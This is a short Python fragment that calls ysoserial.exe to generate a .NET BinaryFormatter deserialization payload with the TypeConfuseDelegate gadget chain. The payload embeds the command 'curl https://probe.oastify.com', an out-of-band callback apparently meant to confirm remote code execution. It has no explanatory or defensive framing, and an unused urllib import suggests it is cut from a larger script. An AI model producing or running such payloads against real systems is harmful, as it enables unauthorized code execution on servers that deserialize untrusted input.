import subprocess
import urllib.request
payload = subprocess.check_output(["ysoserial.exe", "-g", "TypeConfuseDelegate", "-f", "BinaryFormatter", "-c", "curl https://probe.oastify.com"])
